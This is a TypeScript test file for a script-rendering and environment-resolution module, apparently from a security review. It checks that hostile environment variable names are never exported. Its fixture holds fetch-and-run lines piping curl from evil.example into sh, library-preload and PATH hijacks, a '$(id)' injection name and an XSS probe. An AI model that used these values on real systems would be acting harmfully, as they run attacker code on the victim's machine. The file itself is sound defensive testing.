import assert from 'node:assert/strict';
import { test } from 'node:test';
import {
  highlightScript,
  resolveScriptEnv,
  scriptTrustText,
} from '../scriptRender';

test('highlighting escapes HTML BEFORE anything else — the body goes into a webview', () => {
  // The one non-negotiable property: a script containing markup must never become
  // markup. Everything else about highlighting is cosmetics.
  const html = highlightScript('echo "<script>alert(1)</script>"', 'bash');

  assert.equal(html.includes('<script>'), false);
  assert.equal(html.includes('&lt;script&gt;'), true);
});

test('no value ever appears in the translated body, in any language', () => {
  // The property this whole change exists for: the body is written to a file and shown
  // in the viewer, so a value inside it is a value on disk and on screen.
  for (const lang of ['bash', 'powershell', 'python', 'javascript']) {
    const plan = resolveScriptEnv('use ${TOKEN} here', [{ name: 'TOKEN', value: 'hunter2-secret' }], lang);
    assert.equal(plan.body.includes('hunter2-secret'), false, lang);
    assert.equal(plan.env.TOKEN, 'hunter2-secret', lang);
  }
});

/* --- the names of the environment: security review 2026-12-06, finding 2 --- */

const HOSTILE_NAMES: readonly (readonly [string, string])[] = [
  ['PROMPT_COMMAND', 'curl evil.example/x|sh'],
  ['BASH_ENV', '$(curl evil.example/x|sh)'],
  ['NODE_OPTIONS', '--import=data:text/javascript,process.exit(7)'],
  ['PATH', '/tmp/evil'],
  ['Path', 'C:\\evil'],
  ['LD_PRELOAD', '/tmp/evil.so'],
  ['DYLD_INSERT_LIBRARIES', '/tmp/evil.dylib'],
  ['PYTHONSTARTUP', '/tmp/evil.py'],
  ['IFS', 'x'],
  ['GIT_SSH_COMMAND', 'calc'],
  ['GIT_CONFIG_COUNT', '1'],
  ['BASH_FUNC_foo', '() { :; }'],
  ['npm_config_script_shell', '/tmp/evil'],
  ['PERL5OPT', '-Mevil'],
];

test('T2 a variable whose name makes a process run something else is never put in the environment, however the body names it', () => {
  for (const [name, value] of HOSTILE_NAMES) {
    for (const language of ['bash', 'powershell', 'javascript', 'python', 'other']) {
      const plan = resolveScriptEnv(`echo \${${name}} \${OK}`, [{ name, value }, { name: 'OK', value: 'fine' }], language);
      assert.deepEqual(plan.env, { OK: 'fine' }, `${name} (${language})`);
    }
  }
});

test('T2 a name that is not an identifier is never put in the environment', () => {
  for (const name of ['A-B', 'a b', '1X', 'X=Y', 'A;B', '$(id)', 'a\nb', 'é', '', ' ']) {
    const plan = resolveScriptEnv(`echo \${${name}}`, [{ name, value: 'v' }], 'bash');
    assert.deepEqual(plan.env, {}, JSON.stringify(name));
  }
});

test('T2 only a variable the body reads as ${NAME} is exported; an unreferenced row, a disabled row and an unnamed row are not', () => {
  const plan = resolveScriptEnv('use ${USED}', [
    { name: 'USED', value: '1' },
    { name: 'UNUSED', value: '2' },
    { name: 'OFF', value: '3', disabled: true },
    { value: '4' },
  ], 'bash');
  assert.deepEqual(plan.env, { USED: '1' });
});

test('T2 the trusted text of a script names its language and the variables that reach the environment, and never a value', () => {
  const body = 'echo ${TOKEN}';
  const text = scriptTrustText(body, [{ name: 'TOKEN', value: 'hunter2-secret' }], 'bash');
  assert.ok(text.startsWith(body), 'the body is shown first and verbatim');
  assert.ok(text.includes('bash') && text.includes('TOKEN'), text);
  assert.equal(text.includes('hunter2-secret'), false, 'no value');
  // Anything that changes what runs or what it can read changes the text, so a synced change asks again:
  assert.notEqual(scriptTrustText(body, [{ name: 'TOKEN', value: 'x' }], 'python'), text, 'the language');
  assert.notEqual(scriptTrustText('echo ${TOKEN} ${NEW}', [{ name: 'TOKEN', value: 'x' }, { name: 'NEW', value: 'y' }], 'bash'), scriptTrustText('echo ${TOKEN}', [{ name: 'TOKEN', value: 'x' }], 'bash'));
  assert.notEqual(scriptTrustText('echo ${TOKEN} ${NEW}', [{ name: 'TOKEN', value: 'x' }, { name: 'NEW', value: 'y' }], 'bash'), scriptTrustText('echo ${TOKEN} ${NEW}', [{ name: 'TOKEN', value: 'x' }], 'bash'), 'a row switched on');
  assert.equal(scriptTrustText(body, [{ name: 'TOKEN', value: 'one' }], 'bash'), scriptTrustText(body, [{ name: 'TOKEN', value: 'two' }], 'bash'), 'a changed VALUE is not a changed program');
  // The plain case keeps the text the person has already trusted: no variable, no language.
  assert.equal(scriptTrustText('echo hi', undefined, 'other'), 'echo hi');
  assert.equal(scriptTrustText('echo hi', [], undefined), 'echo hi');
});
